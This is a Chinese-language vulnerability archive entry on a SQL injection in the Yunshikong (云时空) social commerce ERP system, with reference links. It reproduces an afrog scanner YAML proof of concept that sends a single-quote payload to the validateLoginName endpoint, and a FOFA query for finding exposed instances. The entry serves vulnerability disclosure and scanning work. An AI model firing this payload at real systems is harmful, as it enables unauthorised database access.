---
title: 'yunshikong-erp-sql-injection: 云时空 社会化商业ERP系统存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 云时空 社会化商业ERP系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunshikong-erp-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/R08lYgsXHviQ9Nf6VlgvRcnL86_WGM1U5cfTp-jK9kgWnesndre0MOD5XhLPeCRQRe7vwbUhL4D2BlT_b5sRiJfGNg4AEyx-yTXg4rw5LSm6aWY0XF9bnIG9_ZphuMqYzYJfxaAilPqkNuT9MHaf8Q
references:
- https://github.com/zan8in/afrog/issues/62
- https://github.com/adysec/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9FvalidateLoginName%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/%E4%BA%91%E6%97%B6%E7%A9%BA-%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9F-validateLoginName-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43167326/article/details/137642263
- https://github.com/woshirenji/ERP_SQL-
- https://www.saury.net/2396.html
- https://www.ddpoc.com/DVB-2023-5354.html
- https://stack.chaitin.com/poc/detail/535
- https://www.ddpoc.com/DVB-2021-2745.html
- https://github.com/adminlove520/vulnerability/blob/main/Y24-7%E4%BA%91%E6%97%B6%E7%A9%BA-%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9F-SQL.pdf
---

# yunshikong-erp-sql-injection: 云时空 社会化商业ERP系统存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R08lYgsXHviQ9Nf6VlgvRcnL86_WGM1U5cfTp-jK9kgWnesndre0MOD5XhLPeCRQRe7vwbUhL4D2BlT_b5sRiJfGNg4AEyx-yTXg4rw5LSm6aWY0XF9bnIG9_ZphuMqYzYJfxaAilPqkNuT9MHaf8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：云时空 社会化商业ERP系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

云时空 社会化商业ERP系统存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息FOFA: title="云时空社会化商业ERP"

## PoC

```yaml
id: yunshikong-erp-sql-injection

info:
  name: 云时空 社会化商业ERP系统存在SQL注入漏洞
  author: laohuan12138
  severity: high
  verified: true
  description: |
    云时空 社会化商业ERP系统存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息
    FOFA: title="云时空社会化商业ERP"
  reference:
    - https://wiki.peiqi.tech/wiki/webapp/云时空ERP/云时空%20社会化商业ERP系统%20validateLoginName%20SQL注入漏洞.html

rules:
  r0:
    request:
      method: GET
      path: /sys/user/validateLoginName?loginName=admin'
    expression: response.status == 500 && response.body.bcontains(b"SQLException")
expression: r0()
```

独立文件：[`pocs/2025/2025_yunshikong-erp-sql-injection-云时空-社会化商业erp系统存在sql注入漏洞.yaml`](../../pocs/2025/2025_yunshikong-erp-sql-injection-云时空-社会化商业erp系统存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunshikong-erp-sql-injection.yaml
- https://github.com/zan8in/afrog/issues/62
- https://github.com/adysec/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E4%BA%91%E6%97%B6%E7%A9%BA%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9FvalidateLoginName%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/%E4%BA%91%E6%97%B6%E7%A9%BA-%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9F-validateLoginName-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43167326/article/details/137642263
- https://github.com/woshirenji/ERP_SQL-
- https://www.saury.net/2396.html
- https://www.ddpoc.com/DVB-2023-5354.html
- https://stack.chaitin.com/poc/detail/535
- https://www.ddpoc.com/DVB-2021-2745.html
- https://github.com/adminlove520/vulnerability/blob/main/Y24-7%E4%BA%91%E6%97%B6%E7%A9%BA-%E7%A4%BE%E4%BC%9A%E5%8C%96%E5%95%86%E4%B8%9AERP%E7%B3%BB%E7%BB%9F-SQL.pdf
